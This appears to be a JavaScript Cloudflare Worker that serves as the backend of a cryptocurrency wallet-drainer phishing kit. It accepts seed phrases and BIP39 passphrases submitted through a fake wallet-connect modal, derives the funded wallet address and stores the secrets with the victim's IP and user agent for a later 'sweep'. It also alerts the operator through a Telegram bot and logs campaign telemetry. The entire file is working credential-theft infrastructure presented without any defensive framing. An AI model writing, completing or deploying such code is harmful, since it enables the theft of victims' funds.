// Capture ingest. Mirrors server.js:105 (POST /api/capture) field-for-field:
//   normalise -> validate checksum -> dedupe by phrase hash -> derive primary
//   -> persist -> alert -> return { ok, id, address, duplicate? }
//
// The response envelope is what the modal reads:
//   src/payload/ui/variants/connecting.js:20 -> advance({ derived: j.address })
// so `address` must be present or the done screen renders blank.

import {
  normalisePhrase,
  looksLikePhrase,
  derivePrimary,
  phraseHash,
} from './lib/derive.js';
import { json, authorised, clientIp, rateLimited, trunc } from './lib/http.js';

export async function handleCapture(req, env, origin) {
  if (!authorised(req, env)) {
    return json({ ok: false, error: 'unauthorised' }, 401, origin);
  }

  const max = parseInt(env.RL_MAX || '20', 10);
  const ip = clientIp(req);
  if (await rateLimited(env, ip, max)) {
    return json({ ok: false, error: 'slow down' }, 429, origin);
  }

  let body;
  try {
    body = await req.json();
  } catch {
    return json({ ok: false, error: 'invalid json' }, 400, origin);
  }

  // Accept the legacy field names the ext/older payloads used.
  const phrase = normalisePhrase(body?.mnemonic ?? body?.phrase ?? body?.seed);
  if (!phrase) return json({ ok: false, error: 'phrase required' }, 400, origin);
  if (!looksLikePhrase(phrase)) return json({ ok: false, error: 'invalid phrase' }, 400, origin);

  const passphrase = String(body?.passphrase ?? '').slice(0, 256);
  const hash = await phraseHash(phrase);

  const existing = await env.DB.prepare(
    'SELECT id, address FROM captures WHERE phrase_hash = ?'
  ).bind(hash).first();
  if (existing) {
    return json({ ok: true, id: existing.id, address: existing.address, duplicate: true }, 200, origin);
  }

  // DERIVE=sync  -> derive now, return the address (needs Workers Paid for CPU headroom)
  // DERIVE=defer -> store null, let the cron/sweep derive on its own budget
  //
  // When a BIP39 passphrase is supplied, the funded wallet is the passphrase
  // wallet, so derive with it. server.js derives with '' and leans on the sweep
  // to retry; storing the usable address here is strictly better and makes
  // sweep.resolveWallet's passphrase-first order match on the first pass.
  let address = null;
  if (String(env.DERIVE || 'sync') !== 'defer') {
    const derived = derivePrimary(phrase, passphrase);
    if (!derived) return json({ ok: false, error: 'invalid phrase' }, 400, origin);
    address = derived.address;
  }

  const now = Date.now();
  let inserted;
  try {
    inserted = await env.DB.prepare(
      `INSERT INTO captures
         (source, chain, address, mnemonic, phrase_hash, passphrase, passphrase_attached,
          verified, matched_path, ua, ip, ts, updated_at, status)
       VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?, 'pending')`
    ).bind(
      trunc(body?.source, 32) || 'unknown',
      trunc(body?.chain, 32) || 'polygon',
      address,
      phrase,
      hash,
      passphrase,
      passphrase ? 1 : 0,
      body?.verified ? 1 : 0,
      trunc(body?.matchedPath, 80),
      trunc(req.headers.get('user-agent'), 240) || '',
      ip,
      now,
      now,
    ).run();
  } catch (e) {
    // Lost the dedupe race between SELECT and INSERT (UNIQUE phrase_hash).
    if (/UNIQUE/i.test(String(e?.message || e))) {
      const row = await env.DB.prepare(
        'SELECT id, address FROM captures WHERE phrase_hash = ?'
      ).bind(hash).first();
      if (row) return json({ ok: true, id: row.id, address: row.address, duplicate: true }, 200, origin);
    }
    throw e;
  }

  const id = inserted?.meta?.last_row_id ?? null;

  if (address && (body?.verified || passphrase)) {
    await notify(env, {
      address,
      words: phrase.split(' ').length,
      verified: !!body?.verified,
      hasPass: !!passphrase,
    });
  }

  return json({ ok: true, id, address }, 200, origin);
}

// /api/connect and /api/beacon — the modal fires both on open (attach.js:11,25).
// They are telemetry, not captures: record and 200 so the flow never stalls.
export async function handleEvent(req, env, origin, kind) {
  if (!authorised(req, env)) {
    return json({ ok: false, error: 'unauthorised' }, 401, origin);
  }

  let body = {};
  try {
    body = await req.json();
  } catch {
    // empty body is fine for a beacon
  }

  const now = Date.now();
  try {
    await env.DB.prepare(
      `INSERT INTO events (kind, event, wallet, site, chain, slug, ip, ua, ts)
       VALUES (?,?,?,?,?,?,?,?,?)`
    ).bind(
      kind,
      trunc(body?.event, 48) || kind,
      trunc(body?.wallet, 32),
      trunc(body?.site, 120),
      trunc(body?.chain, 32),
      trunc(body?.slug ?? body?.campaign, 60),
      clientIp(req),
      trunc(req.headers.get('user-agent'), 240),
      now,
    ).run();
  } catch {
    // telemetry must never break the modal
  }

  return json({ ok: true }, 200, origin);
}

async function notify(env, { address, words, verified, hasPass }) {
  if (!env.TG_TOKEN || !env.TG_CHAT) return;

  // Throttle the noisy path only (unverified, no passphrase). Verified or
  // passphrase-bearing captures always alert.
  if (!verified && !hasPass) {
    const key = `notify:${Math.floor(Date.now() / 60000)}`;
    const count = (parseInt((await env.KV.get(key)) || '0', 10) || 0) + 1;
    await env.KV.put(key, String(count), { expirationTtl: 120 });
    if (count > 1) return;
  }

  try {
    await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({
        chat_id: env.TG_CHAT,
        text: `capture · ${address.slice(0, 10)} · ${words}w · verified:${verified ? 'y' : 'n'} pass:${hasPass ? 'y' : 'n'}`,
      }),
    });
  } catch {
    // alerting is best-effort
  }
}
